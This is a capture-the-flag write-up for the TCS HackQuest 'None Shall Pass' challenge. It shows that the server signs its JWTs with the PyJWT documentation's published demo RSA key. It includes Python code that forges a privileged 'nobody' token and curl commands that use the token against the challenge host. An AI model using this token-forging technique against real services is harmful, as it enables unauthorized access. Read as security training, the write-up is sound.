# None Shall Pass — TCS HackQuest (500 pts)

> “None shall pass!” The gatekeeper stands firm, guarding the realm of high privilege. Yet even the strongest magic hides a flaw. Inspect the login flow, study the key's origins, and see if you can walk where no one is meant to tread. No brute force—just the wisdom to find what nobody sees.

**Flag (accepted):** `HQ11{b523c5ea721e847ea4142d35df228363}`

> The dashboard re-mints the flag over time. The accepted capture above is the
> 10:59:05 IST rotation. A fresh value can be produced at any time with
> `python3 solve.py`; the dashboard screenshot below shows a later rotation
> from the same session.

---

## First look

The landing page is a login form with a role picker and a password field. The
roles are `admin` (“Administrator”), `nobody` (“TCS HackQuester”), and `guest`.

![The login page](screenshots/01-login.png)

The guest account is open with `guest:test`. Logging in returns a `302` to
`/dashboard` and sets a `token` cookie. The cookie is an RS256 JWT:

```json
{
  "name": "guest",
  "id": 1666,
  "role": "guest",
  "exp": 1796450497
}
```

![Guest dashboard](screenshots/02-guest-dashboard.png)

The dashboard renders the role server-side. The admin utility block is hidden by
client-side JavaScript unless the role contains `admin` or `questnight`, but
the page also links to a JWT decoder/verifier at `/jwt`.

## The login flow and the key

The JWT page is the interesting part. It decodes a token and verifies the
signature against the server's “Default Public Key”, which it fetches from
`/key`:

![The server public key from /key](screenshots/03-server-public-key.png)

```http
GET /key
Cookie: token=<any valid token>
```

returns a 2048-bit RSA public key:

```
-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAwhvqCC+37A+UXgcvDl+7
...
FwIDAQAB
-----END PUBLIC KEY-----
```

The decoder verifies the guest token against this key:

![Guest JWT decoded with the server key](screenshots/04-guest-token-decoded.png)

## The key's origin

The public key is not unique to the challenge. A search for its first line
ends at the PyJWT documentation's RS256 usage example:

`https://pyjwt.readthedocs.io/en/stable/usage.html` →
“Encoding & Decoding Tokens with RS256 (RSA)”.

That example ships a complete **demo keypair** — and the private half is
printed in the docs:

![The private key is published in the PyJWT docs](screenshots/07-key-origin.png)

The private key reproduces the server's `/key` public key exactly:

```text
MATCH: /key is the public half of the PyJWT docs demo keypair
```

So the “strongest magic” is a copied tutorial key. Anyone who reads the docs
can sign tokens the server will trust.

## Forging the token

The server accepts the roles `admin`, `guest`, and `nobody`; `questnight` (the
other name in the dashboard's client-side check) is rejected. The flag is
reserved for `nobody` — the “TCS HackQuester” role.

Sign a token with the published private key:

```python
import time, jwt

payload = {
    "name": "nobody",
    "id": 1158,
    "role": "nobody",
    "exp": int(time.time()) + 86400,
}
token = jwt.encode(payload, open("artifacts/private_key.pem", "rb").read(),
                   algorithm="RS256")
```

The `/jwt` page verifies the forged token against the same `/key` public key
and decodes it as `role: nobody`:

![Forged nobody token verified by the server key](screenshots/05-forged-nobody-token.png)

## The flag

Send the forged token as the `token` cookie to `/dashboard`:

```http
GET /dashboard
Cookie: token=<forged nobody JWT>
```

The dashboard switches from the normal welcome text to the flag:

> Hi TCS HackQuester, Here is the flag you were seeking :
> `HQ11{b523c5ea721e847ea4142d35df228363}`

![Dashboard with the flag](screenshots/06-flag-dashboard.png)

The screenshot above was taken on a later rotation; the accepted value is the
one written at the top of this writeup. The server mints a fresh flag over
time, so both are valid captures from the same exploit.

## What requests went out

```bash
# 1. normal guest login (guest:test)
curl -i -X POST http://challenge.tcshackquest.com:22299/login \
  -d 'role=guest&password=test'          # 302, Set-Cookie: token=<RS256 JWT>

# 2. read the server's public key (needs any valid token)
curl -s -H "Cookie: token=<guest JWT>" \
  http://challenge.tcshackquest.com:22299/key

# 3. forge a nobody token with the published PyJWT demo private key
python3 solve.py

# 4. use it
curl -s -H "Cookie: token=<forged nobody JWT>" \
  http://challenge.tcshackquest.com:22299/dashboard | grep -o 'HQ11{[^}]*}'
```

`/flag` exists but is a decoy: it renders the dashboard template with an empty
role. The real prize is the `nobody` branch of `/dashboard`.

## Why it works

Three small mistakes line up:

1. **The signing key was copied from public documentation.** The PyJWT RS256
   example publishes both halves of the keypair. The server used that example
   verbatim, so the private key was never private.
2. **The server trusts the token's `role` claim.** Once a token verifies, the
   dashboard uses `role` to decide what to show. There is no server-side
   re-check that the caller actually logged in as that role.
3. **The privileged branch is `nobody`.** The login form's “TCS HackQuester”
   option maps to `role=nobody`, and that is the branch that returns the flag.
   The `questnight` string in the client-side script is a red herring; the
   server rejects it.

No password guessing was needed. The login flow only had to reveal the key's
origin.

## Quick reference

```bash
cd "TCS HACQUEST/None Shall Pass"
python3 solve.py --save artifacts/fresh.html
```

The script mints a fresh `nobody` token with the published private key, calls
`/dashboard`, and prints the current flag. The flag rotates, so run it again if
the portal asks for a fresh value.
